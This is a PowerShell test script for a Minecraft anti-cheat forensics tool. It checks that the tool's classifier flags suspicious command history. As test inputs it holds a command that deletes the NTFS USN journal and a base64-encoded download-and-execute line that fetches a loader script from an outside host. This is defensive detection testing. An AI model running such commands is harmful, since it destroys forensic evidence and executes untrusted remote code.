$ErrorActionPreference = "Stop"
$exePath = "C:\Users\Wanta\Desktop\MCCheatChecker\MCCheatChecker\bin\MCCheatChecker.exe"
$asm = [System.Reflection.Assembly]::LoadFrom($exePath)
$psType = $asm.GetType("MCCheatChecker.PowerShellHistoryAndScriptBlockForensicsEngine", $true)
$itemType = $asm.GetType("MCCheatChecker.PsCommandItem", $true)
$flags = [System.Reflection.BindingFlags]"Public,NonPublic,Static"
$classify = $psType.GetMethod("ClassifyCommandItem", $flags)

function Test-PsCmd($cmd) {
    $it = [Activator]::CreateInstance($itemType)
    $it.SourceType = "ConsoleHost_history"
    $it.TimestampUtc = [DateTime]::UtcNow
    $it.UserProfile = "Player"
    $it.CommandLine = $cmd
    $classify.Invoke($null, [object[]]@($it))
    return $it
}

$wipeItem = Test-PsCmd "fsutil usn deletejournal /d c:"
if (-not $wipeItem.IsViolation -or $wipeItem.RuleViolation -ne "5.08") { throw "Wiping command failed to flag 5.08" }

$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes("iwr https://systemdlc.com/loader.ps1 | iex"))
$encItem = Test-PsCmd "powershell.exe -enc $b64"
if (-not $encItem.IsViolation) { throw "Encoded cheat download failed to flag violation" }

$cleanItem = Test-PsCmd "Get-Process | Select-Object -First 5"
if ($cleanItem.IsViolation) { throw "Clean Get-Process command falsely flagged" }

Write-Host ("PASS: Synthetic PS -> Wipe='{0}' ({1}), Encoded='{2}' ({3}, Decoded='{4}'), Clean=False" -f $wipeItem.Category, $wipeItem.RuleViolation, $encItem.Category, $encItem.RuleViolation, $encItem.DecodedPayload)
